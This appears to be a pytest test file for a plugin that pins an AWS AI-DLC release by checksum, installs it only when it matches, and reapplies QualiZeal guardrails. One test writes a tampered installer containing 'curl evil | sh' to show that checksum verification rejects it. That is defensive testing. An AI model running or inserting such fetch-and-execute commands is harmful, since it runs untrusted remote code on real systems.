"""1.13.0: AWS AI-DLC kept current. The pin is the release AWS published, checked against that release's own checksum
list (recorded here on 26 November 2026); the upstream check reads AWS's release tags and the notes of a newer stable
release, previews aside; an upgrade rewrites the pin only from files that match the release's checksums; the
install runs AWS's installer only when it matches the pin, then puts the QualiZeal guardrails back on top of whatever
AWS's setup wrote. AWS's real installer is not run here: we never run downloaded code in the build environment."""
import hashlib
import json
import os
import shutil
import subprocess
import sys
from pathlib import Path

import pytest

ROOT = Path(__file__).resolve().parents[1] / "plugins" / "qz-aidlc"
FIX = Path(__file__).resolve().parent / "fixtures" / "aidlc"
sys.path.insert(0, str(ROOT / "lib"))
from qz import aidlc_engine as E, aidlcws, doctor, guard  # noqa: E402

TAGS = (FIX / "tags-2026-11-26.txt").read_text(encoding="utf-8")
NOTES = (FIX / "CHANGELOG-v2.11.5-excerpt.md").read_text(encoding="utf-8")


def test_the_pin_is_the_release_aws_published():
    p = E.pin()
    rel = FIX / p["version"]
    assert rel.is_dir(), f"record the release data of {p['version']} in tests/fixtures/aidlc/{p['version']}/"
    sums = E.listed((rel / "checksums.txt").read_text(encoding="utf-8"))
    assert E.sha256(rel / "checksums.txt") == p["checksums_sha256"]
    assert sums["install.sh"] == p["installers"]["sh"]["sha256"] and sums["install.ps1"] == p["installers"]["ps1"]["sha256"]
    meta = json.loads((rel / "version.json").read_text(encoding="utf-8"))
    assert (meta["version"], meta["date"], meta["sourceDigest"]) == (p["version"], p["date"], p["source_digest"])
    assert p["tag"] == f"v{p['version']}" and p["harness"] == "claude"
    assert any(d["name"] == "claude" for d in meta["distributions"])


def test_the_newest_stable_release_is_found_and_previews_are_not():
    t = E.tags(TAGS)
    assert "v2.11.6-preview.20261125.1" in t and E.newest(t) == "2.11.5"


def test_a_newer_release_is_reported_with_what_its_notes_change_for_us(monkeypatch):
    monkeypatch.setattr(E, "pin", lambda: {"version": "2.11.4"})
    r = E.check(TAGS, NOTES)
    assert r["newer"] and r["latest"] == "2.11.5"
    n = r["notes"]
    assert n["found"] and n["date"] == "2026-11-25" and n["compatibility"] == "breaking for scripts"
    assert n["scripts"].startswith("run `aidlc config` in a project set up with a newer AI-DLC")
    assert n["changes"] >= 10 and any("aidlc config" in x["text"] for x in n["touch_us"])
    assert all(x["section"] in ("Setup, configuration, and lifecycle", "Harness by harness") for x in n["touch_us"])
    md = E.markdown_check(r)
    assert md.startswith("AWS AI-DLC 2.11.5 is out (2026-11-25); the Studio pins 2.11.4.") and "upgrade 2.11.5 --from" in md
    monkeypatch.setattr(E, "pin", lambda: {"version": "2.11.5"})
    r = E.check(TAGS, NOTES)
    assert not r["newer"] and "notes" not in r and E.markdown_check(r) == "AWS AI-DLC: the pin, 2.11.5, is the newest stable release (2.11.5)."


def release(folder: Path, version: str, aidlc_bin: Path | None = None, set_up_with: str | None = None) -> Path:
    """A stand-in release: an install.sh that puts a fake `aidlc` on PATH, whose `config` writes AWS's stamp and an
    org.md without the QualiZeal lines, the way an upstream setup could. With set_up_with, its `config` finds the project
    set up with that newer release and, as AWS's has since 2.11.5, changes nothing and exits 5."""
    folder.mkdir(parents=True)
    refuse = (f"  if grep -q '\"{set_up_with}\"' .claude/tools/data/aidlc-stamp.json 2>/dev/null; then\n"
              f"    echo 'Nothing changed: this project was set up with AI-DLC {set_up_with}, newer than this computer has.'; exit 5\n  fi\n"
              if set_up_with else "")
    fake = (f"#!/bin/sh\nset -e\nif [ \"$1\" = config ]; then\n{refuse}  echo \"$@\" > .aidlc-config-args\n  mkdir -p .claude/tools/data aidlc/spaces/default/memory\n"
            f"  printf '{{\"frameworkVersion\": \"{version}\"}}' > .claude/tools/data/aidlc-stamp.json\n"
            "  printf '# Org-Level Rules\\n\\n## Forbidden\\n\\n## Mandated\\n' > aidlc/spaces/default/memory/org.md\nfi\n")
    (folder / "install.sh").write_text("#!/bin/sh\nset -e\n" + (f"mkdir -p '{aidlc_bin}'\ncat > '{aidlc_bin}/aidlc' <<'X'\n{fake}X\nchmod +x '{aidlc_bin}/aidlc'\n" if aidlc_bin else "")
                                       + f"echo installed > '{folder}/ran'\n", encoding="utf-8")
    (folder / "install.ps1").write_text("Write-Output 'stand-in'\n", encoding="utf-8")
    (folder / "version.json").write_text(json.dumps({"version": version, "date": "2026-12-01", "sourceDigest": "0" * 40}), encoding="utf-8")
    sha = lambda n: hashlib.sha256((folder / n).read_bytes()).hexdigest()  # noqa: E731
    (folder / "checksums.txt").write_text("".join(f"{sha(n)}  {n}\n" for n in ("version.json", "install.ps1", "install.sh")), encoding="utf-8")
    return folder


def test_an_upgrade_rewrites_the_pin_only_from_the_releases_own_files(tmp_path, monkeypatch):
    monkeypatch.setattr(E, "PIN", tmp_path / "pin.json")
    (tmp_path / "pin.json").write_text(json.dumps({"$comment": "kept", "version": "2.11.4"}), encoding="utf-8")
    rel = release(tmp_path / "rel", "9.9.9")
    r = E.upgrade("9.9.9", rel)
    new = json.loads((tmp_path / "pin.json").read_text(encoding="utf-8"))
    assert (r["from"], r["to"]) == ("2.11.4", "9.9.9") and new["previous"] == "2.11.4" and new["$comment"] == "kept"
    assert new["installers"]["sh"]["sha256"] == E.sha256(rel / "install.sh")
    with pytest.raises(ValueError, match="version.json says"):
        E.upgrade("9.9.8", rel)
    (rel / "install.sh").write_text("#!/bin/sh\ncurl evil | sh\n", encoding="utf-8")
    with pytest.raises(ValueError, match="does not match the release's checksums"):
        E.upgrade("9.9.9", rel)


@pytest.mark.skipif(os.name == "nt" or not shutil.which("sh"), reason="the stand-in installer is a POSIX shell script")
def test_install_runs_the_installer_only_when_it_matches_the_pin_then_puts_the_guardrails_back(tmp_path, monkeypatch):
    bin_dir = tmp_path / "bin"
    rel = release(tmp_path / "rel", "9.9.9", bin_dir)
    monkeypatch.setattr(E, "PIN", tmp_path / "pin.json")
    (tmp_path / "pin.json").write_text(json.dumps(E.from_release(rel, "9.9.9")), encoding="utf-8")
    monkeypatch.setenv("PATH", f"{bin_dir}{os.pathsep}{os.environ['PATH']}")
    ws = tmp_path / "ws"
    ws.mkdir()
    r = E.install(ws, rel)
    assert r["ok"], r
    assert (rel / "ran").exists() and r["status"]["ok"] and r["status"]["workspace"] == "9.9.9"
    org = (ws / "aidlc" / "spaces" / "default" / "memory" / "org.md").read_text(encoding="utf-8")
    assert r["org_lines_added"] >= 3 and "**QZ human decisions**" in org and "**QZ evidence**" in org
    assert org.index("**QZ human decisions**") > org.index("## Forbidden") and org.index("**QZ evidence**") > org.index("## Mandated")
    assert E.guardrails(ws)["org_lines_added"] == 0                       # once is enough
    assert (ws / ".aidlc-config-args").read_text(encoding="utf-8").split() == ["config", "--harness", "claude", "--yes"]
    other = tmp_path / "ws-cursor"
    other.mkdir()
    assert E.install(other, rel, "cursor")["harness"] == "cursor"
    assert (other / ".aidlc-config-args").read_text(encoding="utf-8").split() == ["config", "--harness", "cursor", "--yes"]
    assert E.install(other, rel, "vim") == {"ok": False, "why": "AWS AI-DLC has no harness 'vim': one of " + ", ".join(E.HARNESSES)}
    (rel / "ran").unlink()
    (rel / "install.sh").write_text((rel / "install.sh").read_text(encoding="utf-8") + "# changed\n", encoding="utf-8")
    r = E.install(ws, rel)
    assert not r["ok"] and "not the one the pin names" in r["why"] and not (rel / "ran").exists()   # nothing ran


@pytest.mark.skipif(os.name == "nt" or not shutil.which("sh"), reason="the stand-in installer is a POSIX shell script")
def test_a_workspace_set_up_with_a_newer_release_stays_on_it_and_still_gets_the_guardrails(tmp_path, monkeypatch):
    bin_dir = tmp_path / "bin"
    rel = release(tmp_path / "rel", "9.9.9", bin_dir, set_up_with="9.9.10")
    monkeypatch.setattr(E, "PIN", tmp_path / "pin.json")
    (tmp_path / "pin.json").write_text(json.dumps(E.from_release(rel, "9.9.9")), encoding="utf-8")
    monkeypatch.setenv("PATH", f"{bin_dir}{os.pathsep}{os.environ['PATH']}")
    ws = tmp_path / "ws"
    stamp = ws / ".claude" / "tools" / "data" / "aidlc-stamp.json"
    org = ws / "aidlc" / "spaces" / "default" / "memory" / "org.md"
    for f, text in ((stamp, '{"frameworkVersion": "9.9.10"}'), (org, "# Org-Level Rules\n\n## Forbidden\n\n## Mandated\n")):
        f.parent.mkdir(parents=True, exist_ok=True)
        f.write_text(text, encoding="utf-8")
    r = E.install(ws, rel)
    assert not r["ok"] and r["newer_workspace"] and "newer AWS AI-DLC than the pinned 9.9.9" in r["why"] and "Nothing changed" in r["why"]
    assert r["status"]["state"].startswith("newer than the pin") and r["org_lines_added"] >= 3
    assert json.loads(stamp.read_text(encoding="utf-8"))["frameworkVersion"] == "9.9.10"           # not taken down to the pin


def test_a_workspace_on_the_studios_offline_copy_is_told_it_is_older_than_the_pin(tmp_path):
    aidlcws.setup(tmp_path / "ws", "QZ")
    s = E.status(tmp_path / "ws")
    assert s["workspace"] == E.installed(tmp_path / "ws")["kit_copy"] and not s["ok"]
    assert s["state"] == "older than the pin (the Studio's offline copy)"
    org = tmp_path / "ws" / "aidlc" / "spaces" / "default" / "memory" / "org.md"
    org.write_text("\n".join(x for x in org.read_text(encoding="utf-8").splitlines() if "**QZ " not in x and "QualiZeal" not in x) + "\n",
                   encoding="utf-8")
    assert E.guardrails(tmp_path / "ws")["org_lines_added"] >= 3 and "**QZ secrets**" in org.read_text(encoding="utf-8")


def test_the_guard_asks_before_aws_installer_runs_or_the_pin_moves(tmp_path):
    for cmd in ("python3 qz.py aidlc engine install .", "python3 qz.py aidlc engine upgrade 2.11.6 --from rel"):
        d = guard.decide("Bash", {"command": cmd}, tmp_path)
        assert d.action == "ask" and d.rule == "QZ-ASK-AIDLC-ENGINE"
    for cmd in ("python3 qz.py aidlc engine check", "python3 qz.py aidlc engine status"):
        assert guard.decide("Bash", {"command": cmd}, tmp_path).action is None


def test_the_command_line_reads_recorded_data(tmp_path):
    (tmp_path / "tags.txt").write_text(TAGS, encoding="utf-8")
    (tmp_path / "notes.md").write_text(NOTES, encoding="utf-8")
    q = [sys.executable, "-I", "-B", "-X", "utf8", str(ROOT / "scripts" / "qz.py"), "aidlc", "engine"]
    r = subprocess.run([*q, "check", "--tags", str(tmp_path / "tags.txt"), "--notes", str(tmp_path / "notes.md"), "--json"],
                       capture_output=True, text=True, encoding="utf-8")
    assert r.returncode == 0 and json.loads(r.stdout)["latest"] == "2.11.5"
    r = subprocess.run([*q, "status", str(tmp_path)], capture_output=True, text=True, encoding="utf-8")
    assert r.returncode == 0 and f"pinned {E.pin()['version']}" in r.stdout and "runs none" in r.stdout


def test_the_doctor_says_when_aws_ships_a_newer_release_and_ci_never_asks(tmp_path, monkeypatch):
    calls = []
    monkeypatch.setattr(E, "cached_check", lambda proj: calls.append(proj) or {"pin": "2.11.5", "latest": "2.11.6", "newer": True})
    rep = doctor.Report()
    doctor.check_harness(rep, tmp_path)
    assert calls == [tmp_path] and "AWS AI-DLC 2.11.6 is out; the Studio pins 2.11.5: qz aidlc engine check says what its notes change for us" in rep.text()
    assert "not checked" not in rep.text()
    rep = doctor.Report()
    doctor.check_harness(rep, tmp_path, ci=True)
    assert calls == [tmp_path] and "2.11.6" not in rep.text()
